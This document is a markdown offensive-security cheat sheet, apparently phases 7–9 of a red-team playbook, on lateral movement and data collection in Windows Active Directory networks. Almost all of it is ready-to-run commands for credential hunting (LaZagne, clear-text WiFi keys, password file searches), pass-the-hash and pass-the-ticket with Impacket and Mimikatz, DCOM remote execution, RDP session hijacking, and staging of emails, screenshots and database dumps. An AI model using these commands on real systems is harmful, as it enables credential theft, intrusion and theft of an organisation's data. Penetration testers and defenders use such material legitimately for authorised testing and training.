# Lateral Movement & Collection - Fase 7-9

## Discovery

### Network Discovery
```powershell
# Network shares
net view /domain
net view \\dc01

# Domain computers
Get-ADComputer -Filter * | Select Name, DNSHostName

# Network connections
netstat -ano
arp -a

# Internal port scan
1..1024 | % {echo ((new-object Net.Sockets.TcpClient).Connect("10.0.0.1",$_)) "Port $_ open"} 2>$null
```

### Active Directory Enumeration
```powershell
# BloodHound collection
SharpHound.exe -c All

# PowerView
Import-Module PowerView.ps1
Get-DomainUser
Get-DomainGroup -Identity "Domain Admins"
Get-DomainComputer
Find-LocalAdminAccess
Get-DomainTrust

# ADFind
adfind -b dc=corp,dc=local -f "objectcategory=person"
```

### Credential Hunting
```powershell
# Files with passwords
findstr /si "password" *.txt *.xml *.ini *.config
dir /s *pass* == *cred* == *vnc* == *.config*

# Browser credentials
LaZagne.exe all

# WiFi passwords
netsh wlan show profiles
netsh wlan show profile name="WiFi-Name" key=clear
```

## Lateral Movement

### Pass-the-Hash
```bash
# Impacket
psexec.py -hashes :NTHASH Administrator@target.com
wmiexec.py -hashes :NTHASH Administrator@target.com
smbexec.py -hashes :NTHASH Administrator@target.com

# Mimikatz
sekurlsa::pth /user:Administrator /domain:corp.local /ntlm:NTHASH /run:cmd
```

### Pass-the-Ticket
```powershell
# Export ticket
sekurlsa::tickets /export

# Import ticket
kerberos::ptt ticket.kirbi

# Use ticket
dir \\dc01\c$
```

### Overpass-the-Hash
```powershell
# Get TGT with NTLM hash
sekurlsa::pth /user:Administrator /domain:corp.local /ntlm:NTHASH /run:powershell

# Request service ticket
klist
```

### WinRM
```powershell
# Enable WinRM
Enable-PSRemoting -Force

# Remote execution
Invoke-Command -ComputerName target -ScriptBlock { whoami }
Enter-PSSession -ComputerName target
```

### DCOM
```powershell
# MMC20.Application
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application","target"))
$com.Document.ActiveView.ExecuteShellCommand("cmd",$null,"/c calc.exe","7")

# ShellWindows
$com = [activator]::CreateInstance([type]::GetTypeFromCLSID("9BA05972-F6A8-11CF-A442-00A0C90A8F39","target"))
$com.item().Document.Application.ShellExecute("cmd.exe","/c calc.exe","C:\Windows\System32",$null,0)
```

### RDP Hijacking
```powershell
# List sessions
query user

# Hijack session (need SYSTEM)
tscon <session_id> /dest:rdp-tcp#0
```

## Collection

### Data Staging
```powershell
# Compress data
Compress-Archive -Path C:\Data -DestinationPath C:\temp\data.zip

# 7zip with password
7z a -p"password" archive.7z C:\Data

# Split large files
split -b 50M large_file.zip part_
```

### Screenshot & Keylogging
```powershell
# Screenshot
Add-Type -AssemblyName System.Windows.Forms
[System.Windows.Forms.Screen]::PrimaryScreen | % {
    $bitmap = New-Object System.Drawing.Bitmap($_.Bounds.Width, $_.Bounds.Height)
    $graphics = [System.Drawing.Graphics]::FromImage($bitmap)
    $graphics.CopyFromScreen($_.Bounds.Location, [System.Drawing.Point]::Empty, $_.Bounds.Size)
    $bitmap.Save("C:\temp\screen.png")
}
```

### Email Collection
```powershell
# Outlook COM
$outlook = New-Object -ComObject Outlook.Application
$namespace = $outlook.GetNamespace("MAPI")
$inbox = $namespace.GetDefaultFolder(6)
$inbox.Items | Select Subject, ReceivedTime, SenderName | Export-Csv emails.csv
```

### Database Extraction
```bash
# MySQL
mysqldump -u root -p --all-databases > dump.sql

# MSSQL
sqlcmd -S localhost -U sa -P password -Q "BACKUP DATABASE [db] TO DISK='C:\temp\db.bak'"

# PostgreSQL
pg_dump -U postgres -d database > dump.sql
```
